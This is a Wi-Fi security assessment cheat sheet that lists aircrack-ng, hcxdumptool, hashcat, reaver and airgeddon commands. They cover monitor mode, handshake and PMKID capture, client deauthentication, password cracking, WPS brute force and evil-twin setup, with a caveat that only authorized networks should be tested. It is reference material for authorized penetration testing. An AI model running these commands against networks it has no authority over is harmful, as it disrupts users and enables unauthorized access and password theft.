---
title: "Wi-Fi Security Cheat Sheet: WPA Handshakes, PMKID and WPS"
description: >-
  Wi-Fi assessment commands for monitor mode, network discovery, WPA/WPA2 handshakes, PMKID capture, offline cracking and WPS testing.
icon: wifi
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Wi-Fi

{% hint style="info" %}
**What is Wi-Fi?**

Wi-Fi assessment examines radio exposure, authentication and encryption separately. A captured association or handshake provides evidence about a connection, but password recovery depends on the protocol, capture quality and password strength. Monitor-mode support varies by adapter and driver.
{% endhint %}

Interface and channel changes affect the adapter's current connection. Use the interface names and capture artifacts from your setup.

<details open>

<summary>Monitor Mode &amp; Discovery</summary>

{% code title="run before enabling monitor mode" overflow="wrap" %}
```bash
sudo airmon-ng check kill
```
{% endcode %}

{% code title="requires a monitor-capable card" overflow="wrap" %}
```bash
sudo airmon-ng start wlan0
```
{% endcode %}

{% code title="discovery" overflow="wrap" %}
```bash
sudo airodump-ng wlan0mon
```
{% endcode %}

{% code title="5GHz networks" overflow="wrap" %}
```bash
sudo airodump-ng --band a wlan0mon
```
{% endcode %}

</details>

<details open>

<summary>WPA/WPA2 Handshake Capture</summary>

{% code title="-w writes capture-01.cap" overflow="wrap" %}
```bash
sudo airodump-ng --bssid AA:BB:CC:DD:EE:FF -c 6 -w capture wlan0mon
```
{% endcode %}

{% code title="authorized/owned networks only" overflow="wrap" %}
```bash
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c <client> wlan0mon
```
{% endcode %}

{% code title="validation" overflow="wrap" %}
```bash
aircrack-ng capture-01.cap
```
{% endcode %}

</details>

<details open>

<summary>PMKID (Clientless) Capture</summary>

{% code title="works against PMKID-enabled APs" overflow="wrap" %}
```bash
sudo hcxdumptool -i wlan0mon -o pmkid.pcapng --enable_status=1
```
{% endcode %}

{% code title="modern unified format" overflow="wrap" %}
```bash
hcxpcapngtool -o hash.22000 pmkid.pcapng
```
{% endcode %}

</details>

<details open>

<summary>Cracking</summary>

{% code title="CPU" overflow="wrap" %}
```bash
aircrack-ng -w rockyou.txt -b AA:BB:CC:DD:EE:FF capture-01.cap
```
{% endcode %}

{% code title="hashcat mode 22000" overflow="wrap" %}
```bash
hashcat -m 22000 hash.22000 rockyou.txt
```
{% endcode %}

{% code title="targeted brute force" overflow="wrap" %}
```bash
hashcat -m 22000 hash.22000 -a 3 ?d?d?d?d?d?d?d?d
```
{% endcode %}

{% code title="backward compatibility" overflow="wrap" %}
```bash
hashcat -m 2500 capture.hccapx wordlist.txt
```
{% endcode %}

</details>

<details open>

<summary>WPS, Evil Twin &amp; Notes</summary>

{% code title="slow; many APs rate-limit/lock" overflow="wrap" %}
```bash
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv
```
{% endcode %}

{% code title="social-engineering AP attacks" overflow="wrap" %}
```bash
sudo airgeddon
```
{% endcode %}

{% code title="legal/ethics" overflow="wrap" %}
```text
# Only test networks you own or have explicit written authorization for
```
{% endcode %}

</details>
